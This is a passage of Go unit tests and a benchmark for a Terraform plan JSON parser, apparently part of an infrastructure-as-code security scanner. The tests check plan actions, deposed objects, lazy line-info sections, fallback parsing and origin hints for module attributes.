	compared := 0
	for _, path := range append(plans, "sectionsPlan") {
		content := []byte(sectionsPlan)
		if path != "sectionsPlan" {
			var err error
			content, err = os.ReadFile(path)
			require.NoError(t, err)
		}
		whole, ok := parseTFPlanContent(content)
		if !ok {
			continue
		}
		compared++
		want, _ := whole[TfplanMetaKey].(map[string]interface{})
		got, ok := parseTFPlanMetaLineInfo(content)
		require.Equal(t, len(want) > 0, ok, path)
		if ok {
			require.Equal(t, want, got, path)
		}
	}
	require.NotZero(t, compared)
}

// A deleted data source is left out of the metadata whichever way its change is repeated.
func TestParseTFPlanMetaLineInfoRepeatedChangeKeys(t *testing.T) {
	for name, change := range map[string]string{
		"delete":              `"change":{"actions":["delete"]}`,
		"delete then null":    `"change":{"actions":["delete"]},"change":null`,
		"null then delete":    `"change":null,"change":{"actions":["delete"]}`,
		"delete then unknown": `"change":{"actions":["delete"]},"change":{"after_unknown":{"id":true}}`,
		"unknown then delete": `"change":{"after_unknown":{"id":true}},"change":{"actions":["delete"]}`,
		"read then unknown":   `"change":{"actions":["read"],"after_unknown":{"id":true}},"change":{"after_unknown":null}`,
		"import":              `"change":{"actions":["no-op"],"importing":{"id":"x"}}`,
		"null import":         `"change":{"actions":["no-op"],"importing":null}`,
		"import then none":    `"change":{"actions":["no-op"],"importing":{"id":"x"}},"change":{"actions":["no-op"]}`,
		"none then import":    `"change":{"actions":["update"]},"change":{"actions":["no-op"],"importing":{}}`,
		"import then null":    `"change":{"actions":["no-op"],"importing":{"id":"x"},"importing":null}`,
	} {
		t.Run(name, func(t *testing.T) {
			content := []byte(`{"format_version":"1.2",
  "planned_values":{"root_module":{"resources":[{"address":"aws_s3_bucket.b","mode":"managed","type":"aws_s3_bucket","name":"b","values":{}}]}},
  "prior_state":{"format_version":"1.0","values":{"root_module":{"resources":[
    {"address":"data.aws_ami.a","mode":"data","type":"aws_ami","name":"a","values":{"id":"x"}}]}}},
  "resource_changes":[{"address":"data.aws_ami.a",` + change + `},{"address":"aws_s3_bucket.b",` + change + `}]}`)
			whole, ok := parseTFPlanContent(content)
			require.True(t, ok)
			got, ok := parseTFPlanMetaLineInfo(content)
			require.True(t, ok)
			require.Equal(t, whole[TfplanMetaKey], got)
		})
	}
}

// A deposed object left by an interrupted replacement shares the live resource's address: the
// metadata-only parse keeps the live resource's action, as the whole parse does, and the parse
// rules read reports that action, not the deposed object's own change.
func TestParseTFPlanMetaLineInfoDeposedChange(t *testing.T) {
	for name, tc := range map[string]struct{ changes, action string }{
		"deposed first": {`{"address":"aws_s3_bucket.b","deposed":"00000001","change":{"actions":["delete"]}},{"address":"aws_s3_bucket.b","change":{"actions":["create"]}}`, "create"},
		"deposed last":  {`{"address":"aws_s3_bucket.b","change":{"actions":["update"]}},{"address":"aws_s3_bucket.b","deposed":"00000001","change":{"actions":["delete"]}}`, "update"},
		"null deposed":  {`{"address":"aws_s3_bucket.b","deposed":null,"change":{"actions":["delete","create"]}}`, "replace"},
	} {
		t.Run(name, func(t *testing.T) {
			content := []byte(`{"format_version":"1.2",
  "planned_values":{"root_module":{"resources":[{"address":"aws_s3_bucket.b","mode":"managed","type":"aws_s3_bucket","name":"b","values":{}}]}},
  "resource_changes":[` + tc.changes + `]}`)
			whole, ok := parseTFPlanContent(content)
			require.True(t, ok)
			got, ok := parseTFPlanMetaLineInfo(content)
			require.True(t, ok)
			require.Equal(t, whole[TfplanMetaKey], got)
			require.Equal(t, tc.action, got.(map[string]interface{})["aws_s3_bucket"].(map[string]interface{})["b"].(map[string]interface{})["plan_action"])

			_, docs, _, _, err := (&Parser{}).Parse(context.Background(), content, "plan.json", 1)
			require.NoError(t, err)
			require.Len(t, docs, 1)
			meta := docs[0][TfplanMetaKey].(map[string]interface{})["aws_s3_bucket"].(map[string]interface{})
			require.Equal(t, tc.action, meta["b"].(map[string]interface{})["plan_action"])
		})
	}
}

// The changes of a plan are read in order with their change object, action and import, a deposed
// object told apart from the current object at its address.
func TestReadPlanChanges(t *testing.T) {
	changes, ok := ReadPlanChanges([]byte(`{"format_version":"1.2","resource_changes":[
  {"address":"aws_s3_bucket.b","change":{"actions":["update"],"before":{"acl":"private"}}},
  {"address":"aws_s3_bucket.b","deposed":"00000001","change":{"actions":["delete"]}},
  {"address":"aws_s3_bucket.c","deposed":null,"change":{"actions":["update","create"]}},
  {"address":"aws_s3_bucket.d","deposed":"","change":null},
  {"address":"aws_s3_bucket.e","change":{"actions":["no-op"],"importing":{"id":"e"}}},
  {"address":"aws_s3_bucket.f","change":{"actions":["create"],"importing":null}}]}`))
	require.True(t, ok)
	require.Equal(t, []PlanChange{
		{Address: "aws_s3_bucket.b", Action: "update"},
		{Address: "aws_s3_bucket.b", Deposed: "00000001", Action: "delete"},
		{Address: "aws_s3_bucket.c"},
		{Address: "aws_s3_bucket.d", Deposed: invalidDeposedKey},
		{Address: "aws_s3_bucket.e", Action: "no_op", Importing: true},
		{Address: "aws_s3_bucket.f", Action: "create"},
	}, changes)

	changes, ok = ReadPlanChanges([]byte(`{"format_version":"1.2"}`))
	require.True(t, ok)
	require.Empty(t, changes)
	_, ok = ReadPlanChanges([]byte(`{"resource_changes":[],"resource_changes":[]}`))
	require.False(t, ok)
}

func TestParseLineInfo_tfplanMatchesParseResourceSection(t *testing.T) {
	content := []byte(sectionsPlan)
	docs, ok := (&Parser{}).ParseLineInfo(content, "plan.json")
	require.True(t, ok)
	require.Len(t, docs, 1)
	require.ElementsMatch(t, []string{"resource", "configuration"}, keysOf(docs[0]))
	whole := annotatedPlanParse(t, content)
	for _, section := range []string{"resource", "configuration"} {
		require.JSONEq(t, mustJSON(t, whole[section]), mustJSON(t, docs[0][section]), section)
	}

	// The change list is built on demand, annotated as a whole parse is.
	changes, ok := (&Parser{}).ParseLineInfoSection(content, "plan.json", "resource_changes")
	require.True(t, ok)
	require.JSONEq(t, mustJSON(t, whole["resource_changes"]), mustJSON(t, changes))
	data, ok := (&Parser{}).ParseLineInfoSection(content, "plan.json", "data")
	require.True(t, ok)
	require.JSONEq(t, mustJSON(t, whole["data"]), mustJSON(t, data))
	for _, name := range []string{"resource", "configuration", "missing"} {
		_, ok = (&Parser{}).ParseLineInfoSection(content, "plan.json", name)
		require.False(t, ok, "%s is not a lazy section", name)
	}
	_, ok = (&Parser{}).ParseLineInfoSection([]byte(`{"Resources": {}}`), "plan.json", "resource_changes")
	require.False(t, ok, "other JSON has none")

	_, ok = (&Parser{}).ParseLineInfo([]byte(`{"Resources": {}}`), "plan.json")
	require.False(t, ok, "other JSON is parsed whole")

	// A plan value naming a file is resolved by the full parse only.
	plan := filepath.FromSlash("/scan/plan.json")
	p := &Parser{FS: vfs.NewMemFS(map[string][]byte{filepath.FromSlash("/scan/policy.json"): []byte(`{}`)})}
	withFile := strings.Replace(sectionsPlan, `"logs-planned"`, `"policy.json"`, 1)
	_, ok = p.ParseLineInfo([]byte(withFile), plan)
	require.False(t, ok, "a plan referencing a file is parsed whole")
	_, ok = p.ParseLineInfoSection([]byte(withFile), plan, "resource_changes")
	require.False(t, ok, "its whole parse already holds every section")
}

// TestParse_tfplanHeaderLinesFollowTheirSection checks that a resource that
// already exists points at its planned values, which rules read, rather than
// at its prior state, that a data source points at its prior state, and that
// resources of child modules have header lines too.
func TestParse_tfplanHeaderLinesFollowTheirSection(t *testing.T) {
	content := []byte(sectionsPlan)
	_, docs, _, _, err := (&Parser{}).Parse(context.Background(), content, "plan.json", 15)
	require.NoError(t, err)
	doc := docs[0]

	// Each "values" key sits on the line above its first attribute.
	headerLine := func(firstAttribute string) float64 {
		i := strings.Index(sectionsPlan, firstAttribute)
		require.GreaterOrEqual(t, i, 0, firstAttribute)
		return float64(strings.Count(sectionsPlan[:i], "\n"))
	}
	lineOf := func(section, typ, key string) interface{} {
		lines := doc[section].(map[string]interface{})[typ].(map[string]interface{})["_dd_lines"]
		return lines.(map[string]interface{})["_dd_"+key].(map[string]interface{})["_dd_line"]
	}
	require.Equal(t, headerLine(`"bucket": "logs-planned"`), lineOf("resource", "aws_s3_bucket", "logs"))
	require.Equal(t, headerLine(`"bucket": "app-eu"`), lineOf("resource", "aws_s3_bucket", `module.app.logs["eu"]`))
	require.Equal(t, headerLine(`"json": "{}"`), lineOf("data", "aws_iam_policy_document", "read"))
	require.NotContains(t, doc["data"].(map[string]interface{})["aws_iam_policy_document"], "old",
		"a data source being deleted is not read from prior_state")
}

func TestParse_tfplanFallsBackToWholeParse(t *testing.T) {
	for name, content := range map[string]string{
		"repeated section":         `{"format_version": "1.2", "planned_values": {"root_module": {}}, "planned_values": {"root_module": {}}}`,
		"unsupported version":      `{"format_version": "9.0", "planned_values": {"root_module": {}}}`,
		"planned_values not a map": `{"format_version": "1.2", "planned_values": [], "x": 1}`,
		"no root module":           `{"format_version": "1.2", "planned_values": {}, "configuration": []}`,
	} {
		t.Run(name, func(t *testing.T) {
			_, ok := parseTFPlanContent([]byte(content))
			require.False(t, ok)
			_, ok = parseTFPlanLineInfo([]byte(content))
			require.False(t, ok)
		})
	}
	// A plan without a root module stays a plain JSON document instead of
	// panicking.
	_, docs, _, _, err := (&Parser{}).Parse(context.Background(),
		[]byte(`{"format_version": "1.2", "planned_values": {}, "configuration": []}`), "plan.json", 15)
	require.NoError(t, err)
	require.NotContains(t, docs[0], "resource")
	// An unsupported plan stays a plain JSON document, as before.
	_, docs, _, _, err = (&Parser{}).Parse(context.Background(),
		[]byte(`{"format_version": "9.0", "planned_values": {"root_module": {}}}`), "plan.json", 15)
	require.NoError(t, err)
	require.Contains(t, docs[0], "planned_values")
	require.NotContains(t, docs[0], "resource")
}

func mustJSON(t *testing.T, v interface{}) string {
	t.Helper()
	b, err := json.Marshal(v)
	require.NoError(t, err)
	return string(b)
}

func keysOf(doc model.Document) []string {
	keys := make([]string, 0, len(doc))
	for k := range doc {
		keys = append(keys, k)
	}
	return keys
}

// The expected evaluation document is the one the legacy parser gives,
// written independently of both parser paths below. Line-marker changes are tested
// separately: the rule-facing document must keep the existing contract.
func TestTFPlanEvaluationContractUnchanged(t *testing.T) {
	baseline, err := os.ReadFile("testdata/tfplan_eval_contract.json")
	require.NoError(t, err)
	var expected []model.Document
	require.NoError(t, json.Unmarshal(baseline, &expected))
	require.Len(t, expected, 1)
	for name, content := range map[string][]byte{
		"indented": []byte(sectionsPlan),
		"minified": compactPlan(t),
	} {
		t.Run(name, func(t *testing.T) {
			p := &Parser{}
			_, annotated, _, _, err := p.Parse(context.Background(), content, "plan.json", 15)
			require.NoError(t, err)
			require.Len(t, annotated, 1)
			require.JSONEq(t, mustJSON(t, expected[0]), withoutLineMarkers(t, annotated[0]))
			light, ok := p.ParseUnannotated(content, "plan.json")
			require.True(t, ok)
			require.Len(t, light, 1)
			require.JSONEq(t, mustJSON(t, expected[0]), mustJSON(t, light[0]))
		})
	}
}

// Compare every data value and marker with the whole parse across module,
// index, deletion and serialization-order variants.
func TestLazyDataLineInfoMatchesWholeParse(t *testing.T) {
	var plan map[string]interface{}
	require.NoError(t, json.Unmarshal([]byte(sectionsPlan), &plan))
	prior := plan["prior_state"].(map[string]interface{})["values"].(map[string]interface{})
	root := prior["root_module"].(map[string]interface{})
	values := map[string]interface{}{
		"name":            "web",
		"securityContext": map[string]interface{}{"capabilities": map[string]interface{}{"add": []interface{}{"NET_ADMIN", "SYS_ADMIN"}}},
		"heterogeneous":   []interface{}{map[string]interface{}{"a": 1}, nil, map[string]interface{}{"b": []interface{}{"x", "y"}}},
	}
	resource := func(address, name string, index interface{}) map[string]interface{} {
		r := map[string]interface{}{"address": address, "mode": "data", "type": "kubernetes_pod", "name": name, "values": values}
		if index != nil {
			r["index"] = index
		}
		return r
	}
	root["child_modules"] = []interface{}{
		map[string]interface{}{"address": "module.z", "resources": []interface{}{resource("data.kubernetes_pod.indexed[0]", "indexed", 0)}},
		map[string]interface{}{"address": "module.a", "child_modules": []interface{}{
			map[string]interface{}{"address": "module.a.module.nested", "resources": []interface{}{
				resource("data.kubernetes_pod.each", "each", "eu.]"),
			}},
		}},
	}
	root["resources"] = append(root["resources"].([]interface{}), resource("data.kubernetes_pod.root", "root", nil))
	// Children serialize before root resources, and the explicit traversal's
	// stack visits sibling modules in reverse order.
	content, err := json.MarshalIndent(plan, "", "  ")
	require.NoError(t, err)
	for name, content := range map[string][]byte{
		"indented": content,
		"minified": func() []byte { b, e := json.Marshal(plan); require.NoError(t, e); return b }(),
	} {
		t.Run(name, func(t *testing.T) {
			p := &Parser{}
			_, whole, _, _, err := p.Parse(context.Background(), content, "plan.json", 15)
			require.NoError(t, err)
			section, ok := p.ParseLineInfoSection(content, "plan.json", "data")
			require.True(t, ok)
			require.JSONEq(t, mustJSON(t, whole[0]["data"]), mustJSON(t, section))
			data := section.(map[string]interface{})
			require.NotContains(t, data["aws_iam_policy_document"], "old", "deleted data stays excluded")
			require.NotContains(t, data, "aws_s3_bucket", "managed prior state stays excluded")
		})
	}
}

// Check the complete detector-visible projection, including every optional
// section, rather than maintaining an allowlist of only the common paths.
func TestReducedPlanLineInfoCoversWholeDetectorDocument(t *testing.T) {
	p := &Parser{}
	content := []byte(sectionsPlan)
	_, whole, _, _, err := p.Parse(context.Background(), content, "plan.json", 15)
	require.NoError(t, err)
	reduced, ok := p.ParseLineInfo(content, "plan.json")
	require.True(t, ok)
	for _, name := range lazyLineInfoSections {
		section, ok := p.ParseLineInfoSection(content, "plan.json", name)
		if ok {
			reduced[0][name] = section
		}
	}
	expected := whole[0]
	// The metadata section is read for its values, not its lines.
	require.JSONEq(t, withoutLineMarkers(t, expected[TfplanMetaKey]), mustJSON(t, reduced[0][TfplanMetaKey]))
	delete(expected, TfplanMetaKey)
	delete(reduced[0], TfplanMetaKey)
	require.JSONEq(t, mustJSON(t, expected), mustJSON(t, reduced[0]))
}

func TestLazyDataLineInfoHandlesAbsentValues(t *testing.T) {
	for name, suffix := range map[string]string{"missing": "", "null": `,"values":null`, "empty": `,"values":{}`} {
		t.Run(name, func(t *testing.T) {
			content := []byte(`{"format_version":"1.2","planned_values":{"root_module":{}},
"prior_state":{"format_version":"1.0","values":{"root_module":{"resources":[
{"address":"data.test.a","mode":"data","type":"test","name":"a"` + suffix + `}]}}}}`)
			p := &Parser{}
			_, whole, _, _, err := p.Parse(context.Background(), content, "plan.json", 15)
			require.NoError(t, err)
			section, ok := p.ParseLineInfoSection(content, "plan.json", "data")
			require.True(t, ok)
			require.JSONEq(t, mustJSON(t, whole[0]["data"]), mustJSON(t, section))
		})
	}
}

func BenchmarkPriorDataLineInfo(b *testing.B) {
	for _, count := range []int{100, 1000} {
		resources := make([]interface{}, 0, count)
		for i := range count {
			name := fmt.Sprintf("entry_%d", i)
			resources = append(resources, map[string]interface{}{
				"address": "data.test." + name, "mode": "data", "type": "test", "name": name,
				"values": map[string]interface{}{"value": name, "items": []string{"a", "b"}},
			})
		}
		plan := map[string]interface{}{
			"format_version": "1.2",
			"planned_values": map[string]interface{}{"root_module": map[string]interface{}{}},
			"prior_state": map[string]interface{}{"format_version": "1.0", "values": map[string]interface{}{
				"root_module": map[string]interface{}{"resources": resources},
			}},
		}
		content, err := json.MarshalIndent(plan, "", "  ")
		if err != nil {
			b.Fatal(err)
		}
		b.Run(fmt.Sprint(count), func(b *testing.B) {
			p := &Parser{}
			b.SetBytes(int64(len(content)))
			b.ReportAllocs()
			for b.Loop() {
				if _, ok := p.ParseLineInfoSection(content, "plan.json", "data"); !ok {
					b.Fatal("missing data")
				}
			}
		})
	}
}

func TestLazyDataLineInfoDoesNotRetainInputViews(t *testing.T) {
	content := []byte(sectionsPlan)
	data, ok := (&Parser{}).ParseLineInfoSection(content, "plan.json", "data")
	require.True(t, ok)
	expected := mustJSON(t, data)
	clear(content)
	require.JSONEq(t, expected, mustJSON(t, data), "returned keys and values must own their bytes")
}

// TestParsePlanReportsPlan checks that a plan is reported as parsed as a plan
// by both parse paths, and that content that only looks like a plan, which
// falls back to a plain JSON document, is not.
func TestParsePlanReportsPlan(t *testing.T) {
	tests := []struct {
		name    string
		content string
		isPlan  bool
	}{
		{
			name: "plan",
			content: `{"format_version": "1.0", "planned_values": {"root_module": {"resources": [
				{"address": "aws_s3_bucket.main", "type": "aws_s3_bucket", "name": "main", "values": {"acl": "private"}}]}}}`,
			isPlan: true,
		},
		{name: "plan markers without resources", content: `{"format_version": "1.0", "planned_values": {}}`},
		{
			name:    "nested plan markers under a top-level resource map",
			content: `{"resource": {}, "plan": {"format_version": "1.0", "planned_values": {}}}`,
		},
		{name: "plain JSON", content: `{"key": "value"}`},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			p := &Parser{}
			_, ok := p.ParseUnannotated([]byte(tt.content), "file.json")
			require.Equal(t, tt.isPlan, ok)

			out, err := p.ParsePlan(context.Background(), []byte(tt.content), "file.json", 15)
			require.NoError(t, err)
			require.Len(t, out.Documents, 1)
			require.Equal(t, tt.isPlan, out.TerraformPlan)
		})
	}
}

// TestOriginHints_FromPlanConfig verifies that origin hints are correctly derived from
// the plan's configuration section and recorded in the resource's _dd_tfplan_meta entry.
func TestOriginHints_FromPlanConfig(t *testing.T) {
	// Build a minimal plan document that exercises all three origin cases:
	// 1. module_hardcoded: attribute has a constant value in the module resource
	// 2. call: attribute references a variable that the call site sets
	// 3. module_default: attribute references a variable that the call site omits
	doc := model.Document{
		"format_version":    "1.0",
		"terraform_version": "1.5.0",
		"planned_values": map[string]interface{}{
			"root_module": map[string]interface{}{
				"child_modules": []interface{}{
					map[string]interface{}{
						"address": "module.rds",
						"resources": []interface{}{
							map[string]interface{}{
								"address": "module.rds.aws_db_instance.this",
								"mode":    "managed",
								"type":    "aws_db_instance",
								"name":    "this",
								"values": map[string]interface{}{
									"publicly_accessible": false,
									"storage_encrypted":   true,
									"identifier":          "app-db",
								},
							},
						},
					},
				},
			},
		},
		"configuration": map[string]interface{}{
			"root_module": map[string]interface{}{
				"module_calls": map[string]interface{}{
					"rds": map[string]interface{}{
						"source": "./modules/rds",
						// Call sets storage_encrypted but omits publicly_accessible
						"expressions": map[string]interface{}{
							"storage_encrypted": map[string]interface{}{
								"constant_value": true,
							},
						},
						"module": map[string]interface{}{
							"resources": []interface{}{
								map[string]interface{}{
									"address": "aws_db_instance.this",
									"type":    "aws_db_instance",
									"name":    "this",
									"expressions": map[string]interface{}{
										// module_hardcoded: literal constant, no variable reference
										"identifier": map[string]interface{}{
											"constant_value": "hardcoded-db",
										},
										// call: references a variable that the call sets
										"storage_encrypted": map[string]interface{}{
											"references": []interface{}{"var.storage_encrypted"},
										},
										// module_default: references a variable the call does NOT set
										"publicly_accessible": map[string]interface{}{
											"references": []interface{}{"var.publicly_accessible"},
										},
									},
								},
							},
						},
					},
				},
			},
		},
	}

	got, err := parseTFPlan(doc)
	require.NoError(t, err)

	// Navigate to the resource's _dd_tfplan_meta entries
	resourceSection, ok := got["_dd_tfplan_meta"]
	require.True(t, ok, "expected '_dd_tfplan_meta' key in document")
	resourceMap, ok := resourceSection.(map[string]interface{})
	require.True(t, ok)
	dbSection, ok := resourceMap["aws_db_instance"]
	require.True(t, ok, "expected aws_db_instance in resource map")
	dbMap, ok := dbSection.(map[string]interface{})
	require.True(t, ok)

	// Find the module.rds instance (stored under a key containing the module path)
	var attrs map[string]interface{}
	for _, v := range dbMap {
		m, ok := v.(map[string]interface{})
		if !ok {
			continue
		}
		if addr, _ := m["address"].(string); tfaddress.Config(addr) == "module.rds.aws_db_instance.this" {
			attrs = m
			break
		}
	}
	require.NotNil(t, attrs, "could not find module.rds.aws_db_instance.this in resource map")

	// origin hints must be present
	originRaw, ok := attrs["origin"]
	require.True(t, ok, "origin hints should be attached to the resource")
	originMap, ok := originRaw.(map[string]interface{})
	require.True(t, ok)

	getHint := func(attr string) map[string]interface{} {
		h, ok := originMap[attr]
		require.True(t, ok, "origin hint missing for attribute %q", attr)
		m, ok := h.(map[string]interface{})
		require.True(t, ok)
		return m
	}

	// 1. identifier: hardcoded constant in module resource
	identHint := getHint("identifier")
	require.Equal(t, "module_hardcoded", identHint["origin"])
	require.Equal(t, "./modules/rds", identHint["moduleDir"])

	// 2. storage_encrypted: variable reference, call sets it
	encHint := getHint("storage_encrypted")
	require.Equal(t, "call", encHint["origin"])

	// 3. publicly_accessible: variable reference, call omits it
	pubHint := getHint("publicly_accessible")
	require.Equal(t, "module_default", pubHint["origin"])
	require.Equal(t, "publicly_accessible", pubHint["variable"])
	require.Equal(t, "./modules/rds", pubHint["moduleDir"])
}

// TestOriginHints_AbsentAttribute verifies that when a module resource has no "tags" attribute
// in its expressions, the parser still populates origin hints for the attributes it does know
// about (so the detector can detect the absent-attribute case at query time).
func TestOriginHints_AbsentAttribute(t *testing.T) {
	doc := model.Document{
		"format_version":    "1.0",
		"terraform_version": "1.5.0",
		"planned_values": map[string]interface{}{
			"root_module": map[string]interface{}{
				"child_modules": []interface{}{
					map[string]interface{}{
						"address": "module.asg",
						"resources": []interface{}{
							map[string]interface{}{
								"address": "module.asg.aws_launch_template.this",
								"mode":    "managed",
								"type":    "aws_launch_template",
								"name":    "this",
								"values": map[string]interface{}{
									"name":                   "web",
									"vpc_security_group_ids": []interface{}{"sg-123"},
								},
							},
						},
					},
				},
			},
		},
		"configuration": map[string]interface{}{
			"root_module": map[string]interface{}{
				"module_calls": map[string]interface{}{
					"asg": map[string]interface{}{
						"source": "./modules/asg",
						"expressions": map[string]interface{}{
							"security_group_id": map[string]interface{}{
								"constant_value": []interface{}{"sg-123"},
							},
						},
						"module": map[string]interface{}{
							"resources": []interface{}{
								map[string]interface{}{
									"address": "aws_launch_template.this",
									"type":    "aws_launch_template",
									"name":    "this",
									"expressions": map[string]interface{}{
										// "name" is hardcoded: no variable
										"name": map[string]interface{}{
											"constant_value": "web",
										},
										// "vpc_security_group_ids" is driven by a variable the call sets
										"vpc_security_group_ids": map[string]interface{}{
											"references": []interface{}{"var.security_group_id"},
										},
										// "tags" is intentionally absent: the module resource never declares it
									},
								},
							},
						},
					},
				},
			},
		},
	}

	got, err := parseTFPlan(doc)
	require.NoError(t, err)

	// Navigate to the resource's _dd_tfplan_meta entries
	resourceSection := got["_dd_tfplan_meta"].(map[string]interface{})
	ltSection := resourceSection["aws_launch_template"].(map[string]interface{})

	var attrs map[string]interface{}
	for _, v := range ltSection {
		m, ok := v.(map[string]interface{})
		if !ok {
			continue
		}
		if addr, _ := m["address"].(string); tfaddress.Config(addr) == "module.asg.aws_launch_template.this" {
			attrs = m
			break
		}
	}
	require.NotNil(t, attrs)

	// origin hints must be present (populated for the attributes that ARE declared)
	originRaw, ok := attrs["origin"]
	require.True(t, ok, "origin hints should be present")
	originMap := originRaw.(map[string]interface{})

	// "name" should be module_hardcoded (constant in module resource)
	nameHint := originMap["name"].(map[string]interface{})
	require.Equal(t, "module_hardcoded", nameHint["origin"])
	require.Equal(t, "./modules/asg", nameHint["moduleDir"])

	// "vpc_security_group_ids" should be call (call sets security_group_id)
	sgHint := originMap["vpc_security_group_ids"].(map[string]interface{})
	require.Equal(t, "call", sgHint["origin"])

	// "tags" must NOT appear in the origin map: its absence is what the detector checks at query time
	_, tagsPresent := originMap["tags"]
	require.False(t, tagsPresent, "tags should be absent from the origin hints since it is not declared in the module resource")
}

// TestOriginHints_NestedBlocks verifies that hardcoded attributes inside nested blocks
// (e.g. metadata_options { http_endpoint = "enabled" }) are classified correctly.
func TestOriginHints_NestedBlocks(t *testing.T) {
	doc := model.Document{
		"format_version":    "1.0",
		"terraform_version": "1.5.0",
		"planned_values": map[string]interface{}{
			"root_module": map[string]interface{}{
				"child_modules": []interface{}{
					map[string]interface{}{
						"address": "module.ec2",
						"resources": []interface{}{
							map[string]interface{}{
								"address": "module.ec2.aws_instance.this",
								"mode":    "managed",
								"type":    "aws_instance",
								"name":    "this",
								"values":  map[string]interface{}{"ami": "ami-123"},
							},
						},
					},
				},
			},
		},
		"configuration": map[string]interface{}{
			"root_module": map[string]interface{}{
				"module_calls": map[string]interface{}{
					"ec2": map[string]interface{}{
						"source": "./modules/ec2",
						"expressions": map[string]interface{}{
							"ami":         map[string]interface{}{"constant_value": "ami-123"},
							"http_tokens": map[string]interface{}{"constant_value": "required"},
						},
						"module": map[string]interface{}{
							"resources": []interface{}{
								map[string]interface{}{
									"address": "aws_instance.this",
									"type":    "aws_instance",
									"name":    "this",
									"expressions": map[string]interface{}{
										"ami": map[string]interface{}{
											"references": []interface{}{"var.ami"},
										},
										// metadata_options is a nested block: expressed as a list of maps
										"metadata_options": []interface{}{
											map[string]interface{}{
												"http_endpoint": map[string]interface{}{
													"constant_value": "enabled",
												},
												"http_tokens": map[string]interface{}{
													"references": []interface{}{"var.http_tokens"},
												},
											},
										},
									},
								},
							},
						},
					},
				},
			},
		},
	}

	got, err := parseTFPlan(doc)
	require.NoError(t, err)

	resourceSection := got["_dd_tfplan_meta"].(map[string]interface{})
	instanceSection := resourceSection["aws_instance"].(map[string]interface{})

	var attrs map[string]interface{}
	for _, v := range instanceSection {
		m, ok := v.(map[string]interface{})
		if !ok {
			continue
		}
		if addr, _ := m["address"].(string); tfaddress.Config(addr) == "module.ec2.aws_instance.this" {
			attrs = m
			break
		}
	}
	require.NotNil(t, attrs)

	originMap := attrs["origin"].(map[string]interface{})

	// ami is set by call
	amiHint := originMap["ami"].(map[string]interface{})
	require.Equal(t, "call", amiHint["origin"])

	// metadata_options.http_endpoint is hardcoded in the module
	httpEndpointHint := originMap["metadata_options.http_endpoint"].(map[string]interface{})
	require.Equal(t, "module_hardcoded", httpEndpointHint["origin"])
	require.Equal(t, "./modules/ec2", httpEndpointHint["moduleDir"])

	// metadata_options.http_tokens is set by call
	httpTokensHint := originMap["metadata_options.http_tokens"].(map[string]interface{})
	require.Equal(t, "call", httpTokensHint["origin"])
}

func TestPlanAction(t *testing.T) {
	tests := map[string]string{
		`["create"]`:          "create",
		`["update"]`:          "update",
		`["delete","create"]`: "replace",
		`["create","delete"]`: "replace",
		`["delete"]`:          "delete",
		`["read"]`:            "read",
		`["no-op"]`:           "no_op",
		`[]`:                  "",
		`["update","create"]`: "",
		`["forget"]`:          "forget",
		`["create","forget"]`: "replace",
		`["forget","create"]`: "",
		`["delete","forget"]`: "",
		`null`:                "",
	}
	for actions, want := range tests {
		var decoded any
		require.NoError(t, json.Unmarshal([]byte(actions), &decoded))
		list, _ := decoded.([]any)
		require.Equal(t, want, planAction(list), actions)
	}
}

func TestParseTFPlan_PlanActionInMeta(t *testing.T) {
	plan := `{
  "format_version": "1.2",
  "planned_values": {"root_module": {"resources": [
    {"address": "aws_s3_bucket.b[0]", "mode": "managed", "type": "aws_s3_bucket", "name": "b", "index": 0, "values": {}},
    {"address": "aws_s3_bucket.c", "mode": "managed", "type": "aws_s3_bucket", "name": "c", "values": {}}
  ]}},
  "resource_changes": [
    {"address": "aws_s3_bucket.b[0]", "type": "aws_s3_bucket", "name": "b", "index": 0,
     "change": {"actions": ["delete", "create"]}},
    {"address": "aws_s3_bucket.c", "type": "aws_s3_bucket", "name": "c", "change": {"actions": ["no-op"], "importing": {"id": "c"}}}
  ]
}`
	_, docs, _, _, err := (&Parser{}).Parse(context.Background(), []byte(plan), "plan.json", 1)
	require.NoError(t, err)
	require.Len(t, docs, 1)
	meta := docs[0]["_dd_tfplan_meta"].(map[string]interface{})["aws_s3_bucket"].(map[string]interface{})
	require.Equal(t, "replace", meta["b[0]"].(map[string]interface{})["plan_action"])
	require.Equal(t, "no_op", meta["c"].(map[string]interface{})["plan_action"])
	require.Equal(t, true, meta["c"].(map[string]interface{})["plan_importing"], "an unchanged resource can be imported")
	require.NotContains(t, meta["b[0]"], "plan_importing")
}

// TestClassifyExpression_ObjectVariable verifies that an attribute reading a member of an object
// variable is classified by the variable itself, which is what a module call sets.
func TestClassifyExpression_ObjectVariable(t *testing.T) {
	expr := &hcl_plan.Expression{ExpressionData: &hcl_plan.ExpressionData{References: []string{"var.config.acl", "var.config"}}}
	call := &hcl_plan.ModuleCall{Expressions: map[string]*hcl_plan.Expression{"config": {}}}
	origin, variable := classifyExpression(expr, call)
	require.Equal(t, "call", origin)
	require.Equal(t, "config", variable)

	origin, variable = classifyExpression(expr, &hcl_plan.ModuleCall{})
	require.Equal(t, "module_default", origin)
	require.Equal(t, "config", variable)
}

// Repeated nested blocks share an attribute's path: when they disagree on its origin, the hint
// names none, rather than the origin of whichever block was read last.
func TestOriginHints_RepeatedBlocksDisagree(t *testing.T) {
	ingress := func(cidr map[string]interface{}) map[string]interface{} {
		return map[string]interface{}{"cidr_blocks": cidr, "from_port": map[string]interface{}{"constant_value": 22}}
	}
	doc := model.Document{
		"format_version": "1.0",
		"planned_values": map[string]interface{}{"root_module": map[string]interface{}{
			"child_modules": []interface{}{map[string]interface{}{
				"address": "module.net",
				"resources": []interface{}{map[string]interface{}{
					"address": "module.net.aws_security_group.this", "mode": "managed",
					"type": "aws_security_group", "name": "this", "values": map[string]interface{}{},
				}},
			}},
		}},
		"configuration": map[string]interface{}{"root_module": map[string]interface{}{
			"module_calls": map[string]interface{}{"net": map[string]interface{}{
				"source": "./modules/net",
				"module": map[string]interface{}{"resources": []interface{}{map[string]interface{}{
					"address": "aws_security_group.this", "type": "aws_security_group", "name": "this",
					"expressions": map[string]interface{}{"ingress": []interface{}{
						ingress(map[string]interface{}{"constant_value": []interface{}{"0.0.0.0/0"}}),
						ingress(map[string]interface{}{"references": []interface{}{"var.cidrs"}}),
					}},
				}}},
			}},
		}},
	}

	got, err := parseTFPlan(doc)
	require.NoError(t, err)
	meta := got["_dd_tfplan_meta"].(map[string]interface{})["aws_security_group"].(map[string]interface{})
	var origins map[string]interface{}
	for _, v := range meta {
		origins, _ = v.(map[string]interface{})["origin"].(map[string]interface{})
	}
